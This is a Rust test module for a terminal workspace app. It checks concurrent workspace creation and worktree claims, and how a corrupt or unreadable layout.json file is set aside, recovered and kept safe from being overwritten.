    /// Concurrent opens of one folder under their own reservations: one
    /// creates the workspace and every other gets it back, because each
    /// looks for it and inserts under one acquisition of the lock.
    #[test]
    fn concurrent_opens_of_one_folder_make_one_workspace() {
        use std::sync::{Arc, Barrier};
        let store = Arc::new(AppStateStore::default());
        let focused = store.create_workspace();
        let folder = PathBuf::from("/tmp/codemux-concurrent-open-test");
        let racers = 8;
        let barrier = Arc::new(Barrier::new(racers));
        let claims: Vec<WorktreeWorkspaceClaim> = (0..racers)
            .map(|_| {
                let (store, barrier, folder) = (store.clone(), barrier.clone(), folder.clone());
                std::thread::spawn(move || {
                    barrier.wait();
                    store.open_or_create_workspace(
                        folder.clone(),
                        WorkspacePresetLayout::Single,
                        false,
                        Some(AppStateStore::reserve_workspace_id()),
                        |snapshot| {
                            snapshot
                                .workspaces
                                .iter()
                                .find(|w| Path::new(&w.cwd) == folder)
                                .map(|w| w.workspace_id.0.clone())
                        },
                    )
                })
            })
            .collect::<Vec<_>>()
            .into_iter()
            .map(|racer| racer.join().unwrap())
            .collect();

        let snapshot = store.snapshot();
        let at_folder: Vec<&WorkspaceSnapshot> =
            snapshot.workspaces.iter().filter(|w| Path::new(&w.cwd) == folder).collect();
        assert_eq!(at_folder.len(), 1, "one workspace per folder");
        let id = at_folder[0].workspace_id.clone();
        let created: Vec<_> = claims.iter().filter(|claim| matches!(claim, WorktreeWorkspaceClaim::Created(_))).collect();
        assert_eq!(created, [&WorktreeWorkspaceClaim::Created(id.clone())], "exactly one racer creates");
        for claim in &claims {
            if let WorktreeWorkspaceClaim::Adopted(adopted) = claim {
                assert_eq!(adopted, &id.0, "the others get the created workspace back");
            }
        }
        assert_eq!(snapshot.active_workspace_id, focused, "background opens keep the focus");
    }

    #[test]
    fn worktree_claims_use_the_reservation_unless_a_checkout_is_adopted() {
        let store = AppStateStore::default();
        let focused = store.create_workspace();
        let claim = |reserved: Option<WorkspaceId>, adopt: Option<String>| {
            store.adopt_or_create_worktree_workspace_with_selection(
                PathBuf::from("/tmp/codemux-reserved-worktree"),
                WorkspacePresetLayout::Empty,
                "/tmp/codemux-reserved-worktree".into(),
                "feat".into(),
                |_| adopt,
                false,
                None,
                reserved,
            )
        };

        let reserved = AppStateStore::reserve_workspace_id();
        assert_eq!(
            claim(Some(reserved.clone()), None),
            (WorktreeWorkspaceClaim::Created(reserved.clone()), None)
        );
        let workspace = store.find_workspace(&reserved.0).unwrap();
        assert_eq!(workspace.worktree_path.as_deref(), Some("/tmp/codemux-reserved-worktree"));
        assert_eq!(workspace.title, "feat");
        assert_eq!(store.snapshot().active_workspace_id, focused);

        let count = store.snapshot().workspaces.len();
        assert_eq!(
            claim(Some(reserved.clone()), None),
            (WorktreeWorkspaceClaim::Adopted(reserved.0.clone()), None),
            "a retry under the same reservation adopts it"
        );
        let unused = AppStateStore::reserve_workspace_id();
        assert_eq!(
            claim(Some(unused.clone()), Some(reserved.0.clone())),
            (WorktreeWorkspaceClaim::Adopted(reserved.0.clone()), None),
            "a live checkout wins over the reservation"
        );
        assert_eq!(store.snapshot().workspaces.len(), count);
        assert!(store.find_workspace(&unused.0).is_none());
    }

    #[test]
    fn worktree_claim_returns_the_original_terminal_tab() {
        let store = AppStateStore::default();
        let (claim, initial_tab_id) = store.adopt_or_create_worktree_workspace_with_selection(
            PathBuf::from("/tmp/codemux-original-tab"),
            WorkspacePresetLayout::Single,
            "/tmp/codemux-original-tab".into(),
            "original-tab".into(),
            |_| None,
            true,
            None,
            None,
        );
        let WorktreeWorkspaceClaim::Created(workspace_id) = claim else {
            panic!("expected a newly created workspace");
        };
        let original = initial_tab_id
            .as_ref()
            .expect("created worktree has a terminal tab")
            .clone();
        let (second, _) = store.create_tab(&workspace_id.0, TabKind::Terminal).unwrap();
        assert!(store.reorder_tabs(&workspace_id.0, vec![second, original.clone()]));
        store.close_tab(&workspace_id.0, &original).unwrap();
        assert_eq!(initial_tab_id, Some(original));
    }
}

#[cfg(test)]
mod persisted_layout_tests {
    use super::*;

    #[test]
    fn a_missing_layout_is_a_first_launch() {
        let dir = tempfile::tempdir().unwrap();
        assert!(matches!(load_layout_from(&dir.path().join("layout.json")), PersistedLayout::Missing));
    }

    #[test]
    fn an_unreadable_layout_is_kept_aside_not_lost() {
        let dir = tempfile::tempdir().unwrap();
        let path = dir.path().join("layout.json");
        // A layout this build cannot parse, e.g. one a newer build wrote.
        let original = r#"{"workspaces":[{"tabs":[{"kind":"from-the-future"}]}]}"#;
        fs::write(&path, original).unwrap();

        assert!(matches!(load_layout_from(&path), PersistedLayout::Unreadable { preserved: true }));
        assert!(!path.exists(), "nothing may save over it now");
        let aside: Vec<_> = fs::read_dir(dir.path())
            .unwrap()
            .map(|e| e.unwrap().file_name().to_string_lossy().into_owned())
            .filter(|n| n.starts_with("layout.json.unreadable-"))
            .collect();
        assert_eq!(aside.len(), 1);
        assert_eq!(fs::read_to_string(dir.path().join(&aside[0])).unwrap(), original);
        assert!(recovery_pending_at(&path));
    }

    #[test]
    fn queued_recovery_save_and_final_flush_preserve_a_concurrent_repair() {
        const TEST: &str = "state::state_impl::persisted_layout_tests::queued_recovery_save_and_final_flush_preserve_a_concurrent_repair";
        if crate::test_isolation::isolated(TEST) { return; }
        let path = persisted_layout_path().unwrap();
        fs::write(&path, b"broken").unwrap();
        assert!(load_persisted_state_checked().unwrap().is_none());
        let store = AppStateStore::default();
        let fallback = store.snapshot();
        let (entered, writing) = std::sync::mpsc::channel();
        let (release, paused) = std::sync::mpsc::channel();
        persist_debouncer().schedule_pending(PendingPersist::Lazy(Box::new(move || {
            entered.send(()).unwrap();
            paused.recv().unwrap();
            fallback.clone()
        })));
        writing.recv_timeout(Duration::from_secs(10)).unwrap();

        let repaired = serde_json::to_vec(&default_app_state()).unwrap();
        let listed = fs::read_to_string(recovery_marker(&path)).unwrap();
        let backup = path.with_file_name(listed.trim());
        fs::write(&backup, &repaired).unwrap();
        fs::rename(backup, &path).unwrap();
        release.send(()).unwrap();
        flush_persisted_state(&store).unwrap();
        assert_eq!(fs::read(&path).unwrap(), repaired);
        assert!(layout_recovery_pending());
        finish_layout_persistence(&store).unwrap();
        assert_eq!(fs::read(&path).unwrap(), repaired);
        assert_eq!(open_layout(&path).unwrap().0.unwrap().active_workspace_id,
            serde_json::from_slice::<AppStateSnapshot>(&repaired).unwrap().active_workspace_id);
    }

    #[test]
    fn recovery_session_survives_a_second_unreadable_primary_and_shutdown() {
        const TEST: &str = "state::state_impl::persisted_layout_tests::recovery_session_survives_a_second_unreadable_primary_and_shutdown";
        if crate::test_isolation::isolated(TEST) { return; }
        let path = persisted_layout_path().unwrap();
        fs::write(&path, b"first corrupt layout").unwrap();
        assert!(load_persisted_state_checked().unwrap().is_none());
        // Older versions wrote a usable fallback at the primary path.
        save_layout_to(&path, &default_app_state()).unwrap();
        let store = AppStateStore::default();
        store.replace_snapshot(load_persisted_state_checked().unwrap().unwrap());
        let added = store.create_empty_workspace_at_path(path.parent().unwrap().to_owned());
        flush_persisted_state(&store).unwrap();
        let session = recovery_session_path(&path);
        let before_quarantine = fs::read(&session).unwrap();
        fs::write(&path, b"second corrupt layout").unwrap();

        for boot in 0..2 {
            if boot == 1 {
                // Crash boundary: the primary was set aside but the session
                // still has the base from before quarantine.
                fs::write(&session, &before_quarantine).unwrap();
            }
            let loaded = load_persisted_state_checked().unwrap().expect("valid recovery session");
            store.replace_snapshot(loaded);
            assert!(store.find_workspace(&added.0).is_some());
            assert!(load_persisted_state().unwrap().workspaces.iter().any(|ws| ws.workspace_id == added));
            assert!(layout_recovery_pending());
        }
        finish_layout_persistence(&store).unwrap();
        assert!(!path.exists());
        let listed = fs::read_to_string(recovery_marker(&path)).unwrap();
        let copies: Vec<_> = listed.lines().map(|name| path.with_file_name(name)).collect();
        assert_eq!(copies.len(), 2);
        for (copy, original) in copies.iter().zip(["first corrupt layout", "second corrupt layout"]) {
            assert_eq!(fs::read_to_string(copy).unwrap(), original);
            fs::remove_file(copy).unwrap();
        }
        for _ in 0..2 {
            let (loaded, base) = open_layout(&path).unwrap();
            assert!(base.is_none());
            assert!(loaded.unwrap().workspaces.iter().any(|ws| ws.workspace_id == added));
        }
    }

    #[test]
    fn repaired_primary_preserves_recovery_work_with_one_backup() {
        if crate::test_isolation::isolated("state::state_impl::persisted_layout_tests::repaired_primary_preserves_recovery_work_with_one_backup") { return; }
        check_saved_recovery_work(1);
    }

    #[test]
    fn repaired_primary_preserves_recovery_work_with_multiple_backups() {
        if crate::test_isolation::isolated("state::state_impl::persisted_layout_tests::repaired_primary_preserves_recovery_work_with_multiple_backups") { return; }
        check_saved_recovery_work(2);
    }

    fn check_saved_recovery_work(backups: usize) {
        let path = persisted_layout_path().unwrap();
        let dir = path.parent().unwrap();
        for _ in 0..backups {
            fs::write(&path, b"broken").unwrap();
            assert!(load_persisted_state_checked().unwrap().is_none());
        }
        let store = AppStateStore::default();
        let added = store.create_empty_workspace_at_path(dir.join("during-recovery"));
        flush_persisted_state(&store).unwrap();
        let original = fs::read(recovery_session_path(&path)).unwrap();
        let names = fs::read_to_string(recovery_marker(&path)).unwrap();
        let repaired = default_app_state();
        let first = dir.join(names.lines().next().unwrap());
        save_layout_to(&first, &repaired).unwrap();
        fs::rename(first, &path).unwrap();

        for _ in 0..2 {
            store.replace_snapshot(load_persisted_state_checked().unwrap().unwrap());
            assert_eq!(store.snapshot().active_workspace_id, repaired.active_workspace_id);
            assert!(store.find_workspace(&added.0).is_none());
            assert_eq!(layout_recovery_pending(), backups > 1);
            flush_persisted_state(&store).unwrap();
            let copies: Vec<_> = fs::read_dir(dir).unwrap().map(|e| e.unwrap().path())
                .filter(|p| p.file_name().unwrap().to_string_lossy().starts_with("layout.json.recovery-saved-"))
                .collect();
            assert_eq!(copies.len(), 1);
            assert_eq!(fs::read(&copies[0]).unwrap(), original);
            let (saved, _) = read_layout::<AppStateSnapshot>(&copies[0]).unwrap().unwrap();
            assert!(saved.workspaces.iter().any(|ws| ws.workspace_id == added));
        }
    }

    #[test]
    fn retained_recovery_workspace_survives_startup_cleanup_and_reconcile() {
        const TEST: &str = "state::state_impl::persisted_layout_tests::retained_recovery_workspace_survives_startup_cleanup_and_reconcile";
        if crate::test_isolation::isolated(TEST) { return; }
        let path = persisted_layout_path().unwrap();
        let root = path.parent().unwrap();
        fs::write(&path, b"broken").unwrap();
        assert!(load_persisted_state_checked().unwrap().is_none());
        let store = AppStateStore::default();
        let workspace = store.snapshot().active_workspace_id.0;
        let session = store.active_terminal_session_id().unwrap().0;
        let pane = terminal_pane_for_close_intent(&store.snapshot(), &workspace, &session).unwrap().0;
        let explicitly_closed = store.create_empty_workspace_at_path_with_selection(root.to_owned(), false);
        let scrollback = crate::scrollback::scrollback_base();
        assert!(scrollback.starts_with(root));
        let payload = crate::scrollback::ScrollbackPayload {
            workspace_id: workspace.clone(), pane_id: pane.clone(), session_id: session.clone(),
            working_directory: root.display().to_string(), original_command: None, cols: 80, rows: 24,
            data: "saved terminal output".into(), adapter_captures: HashMap::new(), adapter_id: None, alternate_buffer: false,
        };
        crate::scrollback::save_scrollback(&payload).unwrap();
        fs::create_dir_all(scrollback.join("orphan")).unwrap();
        let db = crate::database::DatabaseStore::test_file(&root.join("sync.sqlite"));
        crate::workspaces_sync::reconcile_from_state(&db, &store).unwrap();
        let row = db.list_workspaces_sync().into_iter().find(|r| r.workspace_id.as_ref() == Some(&workspace)).unwrap();
        db.mark_workspace_sync_synced(row.id, Some("linked-cloud-id")).unwrap();
        flush_persisted_state(&store).unwrap();

        let backup = fs::read_to_string(recovery_marker(&path)).unwrap();
        let backup = root.join(backup.trim());
        save_layout_to(&backup, &default_app_state()).unwrap();
        fs::rename(backup, &path).unwrap();
        for _ in 0..2 {
            store.replace_snapshot(load_persisted_state_checked().unwrap().unwrap());
            assert!(store.find_workspace(&workspace).is_none());
            #[cfg(unix)]
            {
                use crate::database::daemon_closes::{DaemonWorkspaceRoute, PendingDaemonClose, PendingTerminalReplacement};
                let replacement = PendingTerminalReplacement {
                    workspace_id: workspace.clone(), old_session_id: session.clone(), replacement_id: uuid::Uuid::new_v4(),
                };
                let successor = replacement.replacement_session_id();
                let live = store.terminal_session_owners(std::slice::from_ref(&replacement));
                assert!(live.contains(&(workspace.clone(), session.clone())));
                let shell = PendingDaemonClose {
                    route: DaemonWorkspaceRoute { workspace_id: workspace.clone(), host_id: None, ssh_target: None },
                    session_id: successor, shell_id: uuid::Uuid::new_v4(),
                };
                let orphan = PendingDaemonClose { session_id: "orphan-session".into(), ..shell.clone() };
                assert_eq!(store.orphaned_daemon_shells(vec![shell, orphan.clone()], &[replacement]), [orphan]);
            }
            let active = store.workspace_ids().into_iter().collect::<Vec<_>>();
            crate::scrollback::cleanup_on_startup(&scrollback, true, layout_recovery_pending(), &active, 1);
            crate::workspaces_sync::reconcile_from_state(&db, &store).unwrap();
            assert_eq!(crate::scrollback::load_scrollback(&workspace, &pane).unwrap().data, payload.data);
            assert!(!scrollback.join("orphan").exists());
            let row = db.list_workspaces_sync().into_iter().find(|r| r.server_id.as_deref() == Some("linked-cloud-id")).unwrap();
            assert!(row.deleted_at.is_none() && !row.dirty);
            flush_persisted_state(&store).unwrap();
        }
        let retained = fs::read_dir(root).unwrap().map(|e| e.unwrap().path())
            .find(|p| p.file_name().unwrap().to_string_lossy().starts_with("layout.json.recovery-saved-")).unwrap();
        fs::copy(&retained, &path).unwrap();
        store.replace_snapshot(load_persisted_state_checked().unwrap().unwrap());
        assert!(terminal_pane_for_close_intent(&store.snapshot(), &workspace, &session).is_some());
        crate::workspaces_sync::reconcile_from_state(&db, &store).unwrap();
        assert_eq!(crate::scrollback::load_scrollback(&workspace, &pane).unwrap().data, payload.data);
        crate::workspaces_sync::record_closed(&db, &explicitly_closed.0).unwrap();
        crate::workspaces_sync::reconcile_from_state(&db, &store).unwrap();
        assert!(db.list_dirty_workspaces_sync().iter().any(|r|
            r.workspace_id.as_deref() == Some(&explicitly_closed.0) && r.deleted_at.is_some()));
        // Discard the copy and boot the repaired primary again: normal cleanup resumes.
        fs::remove_file(retained).unwrap();
        save_layout_to(&path, &default_app_state()).unwrap();
        store.replace_snapshot(load_persisted_state_checked().unwrap().unwrap());
        crate::scrollback::cleanup_on_startup(&scrollback, true, layout_recovery_pending(), &[], 1);
        crate::workspaces_sync::reconcile_from_state(&db, &store).unwrap();
        assert!(crate::scrollback::load_scrollback(&workspace, &pane).is_none());
        assert!(!db.list_workspaces_sync().iter().any(|r| r.id == row.id));
    }

    #[test]
    fn legacy_primary_fallback_yields_to_a_repair_while_another_backup_is_pending() {
        let dir = tempfile::tempdir().unwrap();
        let path = dir.path().join("layout.json");
        for _ in 0..2 {
            fs::write(&path, "broken").unwrap();
            assert!(open_layout(&path).unwrap().1.is_some());
        }
        let legacy = default_app_state();
        save_layout_to(&path, &legacy).unwrap();
        let (loaded, base) = open_layout(&path).unwrap();
        assert_eq!(loaded.unwrap().active_workspace_id, legacy.active_workspace_id);
        let newer = default_app_state();
        write_layout_to(&recovery_session_path(&path),
            &RecoverySnapshot { recovery_base: base.unwrap(), snapshot: &newer }).unwrap();
        assert_eq!(open_layout(&path).unwrap().0.unwrap().active_workspace_id, newer.active_workspace_id);

        let listed = fs::read_to_string(recovery_marker(&path)).unwrap();
        let backups: Vec<_> = listed.lines().map(|name| dir.path().join(name)).collect();
        let repaired = legacy;
        fs::copy(&path, &backups[0]).unwrap();
        fs::rename(&backups[0], &path).unwrap();
        let (loaded, base) = open_layout(&path).unwrap();
        assert_eq!(loaded.unwrap().active_workspace_id, repaired.active_workspace_id);
        assert!(base.is_some());
        fs::remove_file(&backups[1]).unwrap();
        let (loaded, base) = open_layout(&path).unwrap();
        assert_eq!(loaded.unwrap().active_workspace_id, repaired.active_workspace_id);
        assert!(base.is_none());
    }

    #[test]
    fn recovery_outlives_a_restart_after_the_fallback_layout_was_saved() {
        let dir = tempfile::tempdir().unwrap();
        let path = dir.path().join("layout.json");
        fs::write(&path, "not json").unwrap();
        assert!(matches!(load_layout_from(&path), PersistedLayout::Unreadable { preserved: true }));

        // A previous release saved its fallback directly at the primary path.
        save_layout_to(&path, &default_app_state()).unwrap();
        assert!(matches!(load_layout_from(&path), PersistedLayout::Loaded(_)));
        assert!(recovery_pending_at(&path), "a parsable fallback must not end the recovery");

        // Discarding (or restoring) the set-aside copy ends it.
        for entry in fs::read_dir(dir.path()).unwrap() {
            let entry = entry.unwrap();
            if entry.file_name().to_string_lossy().starts_with("layout.json.unreadable-") {
                fs::remove_file(entry.path()).unwrap();
            }
        }
        assert!(!recovery_pending_at(&path));
        open_layout(&path).unwrap();
        assert!(!recovery_marker(&path).exists());
    }

    #[test]
    fn startup_preserves_over_limit_scrollback_until_layout_recovery_ends() {
        let dir = tempfile::tempdir().unwrap();
        let layout = dir.path().join("layout.json");
        let base = dir.path().join("scrollback");
        let workspace = base.join("ws");
        let pane = workspace.join("pane.dat");
        fs::create_dir_all(&workspace).unwrap();
        fs::write(&pane, b"scrollback").unwrap();
        fs::write(&layout, "invalid json").unwrap();

        assert!(matches!(load_layout_from(&layout), PersistedLayout::Unreadable { preserved: true }));
        crate::scrollback::cleanup_on_startup(&base, false, recovery_pending_at(&layout), &[], 1);
        assert_eq!(fs::read(&pane).unwrap(), b"scrollback");

        save_layout_to(&layout, &default_app_state()).unwrap();
        assert!(matches!(load_layout_from(&layout), PersistedLayout::Loaded(_)));
        crate::scrollback::cleanup_on_startup(&base, true, recovery_pending_at(&layout), &[], 1);
        assert_eq!(fs::read(&pane).unwrap(), b"scrollback");

        let backup = fs::read_to_string(recovery_marker(&layout)).unwrap();
        fs::remove_file(dir.path().join(backup.trim())).unwrap();
        // An active workspace survives orphan cleanup, so only the disk cap can evict it.
        crate::scrollback::cleanup_on_startup(&base, true, recovery_pending_at(&layout), &["ws".into()], 1);
        assert!(!workspace.exists());
    }

    #[test]
    fn recovery_waits_for_every_copy_set_aside() {
        let dir = tempfile::tempdir().unwrap();
        let path = dir.path().join("layout.json");
        let asides = |dir: &Path| -> Vec<PathBuf> {
            let mut found: Vec<_> = fs::read_dir(dir)
                .unwrap()
                .map(|e| e.unwrap().path())
                .filter(|p| p.file_name().unwrap().to_string_lossy().starts_with("layout.json.unreadable-"))
                .collect();
            found.sort();
            found
        };
        fs::write(&path, "first broken layout").unwrap();
        assert!(matches!(load_layout_from(&path), PersistedLayout::Unreadable { preserved: true }));
        // The fallback layout later turns unreadable too — in the same
        // millisecond, even: the names still differ.
        fs::write(&path, "second broken layout").unwrap();
        assert!(matches!(load_layout_from(&path), PersistedLayout::Unreadable { preserved: true }));
        let both = asides(dir.path());
        assert_eq!(both.len(), 2);

        fs::remove_file(&both[1]).unwrap();
        assert!(recovery_pending_at(&path), "the first copy still waits");
        fs::remove_file(&both[0]).unwrap();
        assert!(!recovery_pending_at(&path));
    }

    #[test]
    fn a_torn_marker_entry_keeps_recovery_pending_across_restarts() {
        let dir = tempfile::tempdir().unwrap();
        let path = dir.path().join("layout.json");
        // An earlier copy, whose marker entry was torn mid-write.
        fs::write(dir.path().join("layout.json.unreadable-1700000000000-0123abcd"), "earliest").unwrap();
        fs::write(recovery_marker(&path), "layout.json.unreadable-17000").unwrap();

        // Another unreadable layout is set aside, then the fallback saved.
        fs::write(&path, "not json").unwrap();
        assert!(matches!(load_layout_from(&path), PersistedLayout::Unreadable { preserved: true }));
        let marker = fs::read_to_string(recovery_marker(&path)).unwrap();
        assert!(marker.starts_with("layout.json.unreadable-17000\n"), "the torn line stays on its own: {marker:?}");
        save_layout_to(&path, &default_app_state()).unwrap();

        // Even with the newer copy discarded, the torn entry cannot vouch.
        for entry in fs::read_dir(dir.path()).unwrap() {
            let entry = entry.unwrap();
            let name = entry.file_name().to_string_lossy().into_owned();
            if name.starts_with("layout.json.unreadable-") && !name.contains("1700000000000") {
                fs::remove_file(entry.path()).unwrap();
            }
        }
        assert!(recovery_pending_at(&path));
    }

    #[test]
    fn aside_names_are_recognised_exactly() {
        assert!(is_aside_name("layout.json", "layout.json.unreadable-1700000000000-0123abcd"));
        for bad in [
            "layout.json.unreadable-17000",
            "layout.json.unreadable-1700000000000-0123",
            "layout.json.unreadable-x-0123abcd",
            "other.json.unreadable-1-0123abcd",
            "layout.json/copy",
        ] {
            assert!(!is_aside_name("layout.json", bad), "{bad}");
        }
    }

    // Unix only: the directory sync is a Unix step.
    #[cfg(unix)]
    #[test]
    fn the_layout_keeps_its_name_until_its_copy_is_durable() {
        let dir = tempfile::tempdir().unwrap();
        let path = dir.path().join("layout.json");
        let aside = dir.path().join("layout.json.unreadable-1-0123abcd");
        fs::write(&path, "broken layout").unwrap();

        FAIL_DIR_SYNC.with(|fail| fail.set(true));
        assert!(move_no_clobber_durably(&path, &aside).is_err());
        assert_eq!(fs::read_to_string(&path).unwrap(), "broken layout", "the original is still in place");
    }

    #[test]
    fn setting_aside_never_replaces_an_earlier_copy() {
        let dir = tempfile::tempdir().unwrap();
        let path = dir.path().join("layout.json");
        let aside = dir.path().join("layout.json.unreadable-taken");
        fs::write(&path, "newer broken layout").unwrap();
        fs::write(&aside, "earlier copy").unwrap();

        assert!(!set_aside(&path, &aside), "a taken name is refused");
        assert_eq!(fs::read_to_string(&aside).unwrap(), "earlier copy");
        assert_eq!(fs::read_to_string(&path).unwrap(), "newer broken layout");
    }

    // Unix only: a symlink needs no privilege there.
    #[cfg(unix)]
    #[test]
    fn a_layout_link_whose_target_is_gone_is_kept_not_treated_as_a_first_launch() {
        let dir = tempfile::tempdir().unwrap();
        let path = dir.path().join("layout.json");
        let target = dir.path().join("dotfiles-layout.json");
        std::os::unix::fs::symlink(&target, &path).unwrap();

        assert!(matches!(load_layout_from(&path), PersistedLayout::Unreadable { preserved: true }));
        assert!(recovery_pending_at(&path), "so cleanup stays off");
        let kept: Vec<_> = fs::read_dir(dir.path())
            .unwrap()
            .map(|e| e.unwrap().path())
            .filter(|p| p.file_name().unwrap().to_string_lossy().starts_with("layout.json.unreadable-"))
            .collect();
        assert_eq!(kept.len(), 1);
        assert_eq!(fs::read_link(&kept[0]).unwrap(), target, "the link itself is what was kept");

        // A later save writes a fresh layout.json; the kept link is untouched.
        save_layout_to(&path, &default_app_state()).unwrap();
        assert_eq!(fs::read_link(&kept[0]).unwrap(), target);
        assert!(recovery_pending_at(&path));
    }

    #[test]
    fn recovery_state_that_cannot_be_read_still_counts_as_pending() {
        let dir = tempfile::tempdir().unwrap();
        let path = dir.path().join("layout.json");
        // A marker that cannot be read as a file.
        fs::create_dir(recovery_marker(&path)).unwrap();
        assert!(recovery_pending_at(&path));
        fs::remove_dir(recovery_marker(&path)).unwrap();

        // A listed copy whose existence cannot be checked. Unix only: a path
        // through a file is "not a directory" there, while Windows reports
        // it as "path not found".
        #[cfg(unix)]
        {
            fs::write(&path, "{}").unwrap();
            fs::write(recovery_marker(&path), "layout.json/copy\n").unwrap();
            assert!(recovery_pending_at(&path));
            assert!(recovery_marker(&path).exists(), "and the marker is left alone");
        }
    }

    // Unix only: a read-only directory is how this test makes setting the
    // layout aside fail.
    #[cfg(unix)]
    #[test]
    fn a_layout_that_cannot_be_set_aside_is_never_saved_over() {
        use std::os::unix::fs::PermissionsExt;
        let dir = tempfile::tempdir().unwrap();
        let path = dir.path().join("layout.json");
        fs::write(&path, "not json").unwrap();
        fs::set_permissions(dir.path(), fs::Permissions::from_mode(0o555)).unwrap();
        let layout = load_layout_from(&path);
        fs::set_permissions(dir.path(), fs::Permissions::from_mode(0o755)).unwrap();
        assert!(matches!(layout, PersistedLayout::Unreadable { preserved: false }));

        // Writes work again, but saving stays paused for this run.
        TEST_SAVES_BLOCKED.with(|b| b.set(Some(true)));
        let saved = save_layout_to(&path, &default_app_state());
        TEST_SAVES_BLOCKED.with(|b| b.set(None));
        assert!(saved.is_err());
        assert_eq!(fs::read_to_string(&path).unwrap(), "not json", "the only copy is intact");
    }

    #[test]
    fn a_saved_layout_loads() {
        let dir = tempfile::tempdir().unwrap();
        let path = dir.path().join("layout.json");
        fs::write(&path, serde_json::to_string(&default_app_state()).unwrap()).unwrap();
        assert!(matches!(load_layout_from(&path), PersistedLayout::Loaded(_)));
        assert!(path.exists());
    }
}
